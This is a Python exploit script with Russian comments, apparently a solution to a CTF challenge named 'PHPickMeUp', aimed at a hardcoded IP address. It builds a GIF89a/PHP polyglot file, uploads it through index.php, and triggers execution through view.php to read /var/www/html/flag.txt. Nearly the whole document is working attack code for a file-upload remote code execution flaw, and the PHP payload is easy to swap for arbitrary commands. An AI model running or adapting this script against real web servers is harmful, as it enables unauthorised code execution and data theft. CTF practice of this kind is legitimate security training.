import requests
import re

# Адрес целевого сервера
TARGET = "http://158.160.24.189:8080"


def create_gif_with_php(php_code):
    gif_bytes = bytes([
        # Заголовок GIF89a
        0x47, 0x49, 0x46, 0x38, 0x39, 0x61,

        # Размер изображения: 1x1 пиксель
        0x01, 0x00, 0x01, 0x00,

        # Таблица цветов (черный и белый)
        0x80, 0x00, 0x00,
        0xFF, 0xFF, 0xFF,
        0x00, 0x00, 0x00,

        # Управление графикой
        0x21, 0xF9, 0x04, 0x01, 0x00, 0x00, 0x00, 0x00,

        # Дескриптор изображения
        0x2C, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00, 0x01, 0x00, 0x00,

        # Данные пикселя
        0x02, 0x02, 0x44, 0x01, 0x00,

        # Конец GIF
        0x3B
    ])

    # Добавляем PHP код после GIF
    php_payload = f"\n<?php {php_code} ?>".encode()

    return gif_bytes + php_payload


def upload_gif(gif_data):
    print("[1] Загружаю GIF на сервер...")

    # Отправляем POST запрос с файлом
    files = {'image': ('payload.gif', gif_data, 'image/gif')}
    response = requests.post(f"{TARGET}/index.php", files=files, timeout=10)

    # Извлекаем ID файла из ответа
    match = re.search(r'File ID:</strong>\s*([^<\s]+)', response.text)

    if not match:
        print("[-] Ошибка: не удалось загрузить файл")
        return None

    file_id = match.group(1)
    print(f"[+] Файл загружен! ID: {file_id}")

    return file_id


def execute_php(file_id):
    print(f"[2] Выполняем PHP код через view.php...")

    # Обращаемся к view.php с ID файла
    url = f"{TARGET}/view.php?id={file_id}"
    response = requests.get(url, timeout=10)

    # Извлекаем вывод команды из HTML
    # Вывод находится после байтов "GIF89a"
    if "GIF89a" in response.text:
        output = response.text.split("GIF89a", 1)[1]
        # Убираем HTML теги
        output = re.sub(r'<[^>]+>', '', output).strip()
        return output

    return response.text


def get_flag():
    print("="*70)
    print("  Получение флага из PHPickMeUp")
    print("="*70)
    print()

    # Шаг 1: Создаем GIF с командой чтения флага
    print("[Шаг 1] Создаю GIF+PHP...")
    php_code = "readfile('/var/www/html/flag.txt');"
    gif_data = create_gif_with_php(php_code)
    print(f"[+] Создан GIF размером {len(gif_data)} байт")
    print()

    # Шаг 2: Загружаем на сервер
    file_id = upload_gif(gif_data)
    if not file_id:
        return
    print()

    # Шаг 3: Выполняем и получаем результат
    result = execute_php(file_id)
    print("[+] PHP код выполнен!")
    print()

    # Шаг 4: Сохраняем флаг
    print("="*70)
    print("  ФЛАГ ПОЛУЧЕН:")
    print("="*70)

    # Извлекаем только флаг (строка вида centralctf{...})
    flag_match = re.search(r'(centralctf\{[^}]+\})', result)
    if flag_match:
        flag = flag_match.group(1)
        print(f"\n{flag}\n")

        # Сохраняем в файл
        with open("FLAG.txt", "w", encoding='utf-8') as f:
            f.write(flag + "\n")

        print(f"[+] Флаг сохранен в файл FLAG.txt")
    else:
        print("\nПолный вывод:")
        print(result)

    print("\n" + "="*70)


if __name__ == "__main__":
    try:
        get_flag()
    except KeyboardInterrupt:
        print("\n\n[!] Прервано пользователем")
    except Exception as e:
        print(f"\n[!] Ошибка: {e}")
        import traceback
        traceback.print_exc()
